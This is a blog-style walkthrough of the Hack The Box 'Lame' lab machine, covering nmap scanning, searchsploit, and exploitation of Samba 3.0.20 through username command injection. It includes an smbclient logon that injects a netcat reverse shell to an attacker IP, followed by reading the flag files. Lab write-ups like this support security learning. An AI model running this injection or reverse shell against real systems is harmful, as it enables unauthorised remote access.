---
title: "Lame"
description: "My first route through the Hack The Box Lame machine: service discovery and a record of the lab findings."
section: lab
date: "2020-10-01T10:00:00+03:00"
permalink: "/en/posts/lame/"
image:
  path: /assets/img/lame/machine.webp
  alt: "The Lame page on Hack The Box"
lab:
  platform: Hack The Box
  kind: machine
  topic: Linux
  tools: [nmap, searchsploit, smbclient]
---

![The Lame page on Hack The Box](/assets/img/lame/machine.webp)

### Host discovery

We will use Nmap for host discovery.

```shell
ports=$(nmap -p- --min-rate=1000 -T4 10.10.10.3 | grep ^[0-9] | cut -d '/' -f 1 | tr '\n' ',' | sed s/,$//)
nmap -sC -sV -p$ports 10.10.10.3 
```

![The nmap results for Lame](/assets/img/lame/nmap.webp)

The output shows Samba running on port 445. As we will see below, this version is vulnerable.

## Samba exploit

```shell
searchsploit samba 3.0.20
```

> To connect to Samba, make the following configuration change.

```shell
vi /etc/samba/smb.conf
```

Add these settings:

`client min protocol = CORE`

`client max protocol = SMB3`

![The searchsploit results for Samba](/assets/img/lame/searchsploit.webp)

Looking through the code, the issue is that it accepts otherwise forbidden characters in the username. Supplying a username in this form:

> username = "/=`nohup " + payload.encoded + "`"

allows Linux commands to be executed.

## Exploitation

First, start our listener.

```shell
nc -lnvp 443
```

Then try logging in with that username:

```shell
sudo smbclient //10.10.10.3/
logon "./=`nohup nc 10.10.14.29 443 -e /bin/bash`"
```

![The smbclient session](/assets/img/lame/smbclient.webp)

![The terminal running the listener](/assets/img/lame/listener.webp)

The exploit worked. Finally, retrieve the flags:

```shell
cat /root/root.txt
cat /home/makis/user.txt
```

![The two flag files, with their values covered](/assets/img/lame/flags.webp)

> This is the harder route. The Metasploit approach is so straightforward that I will not cover it here.
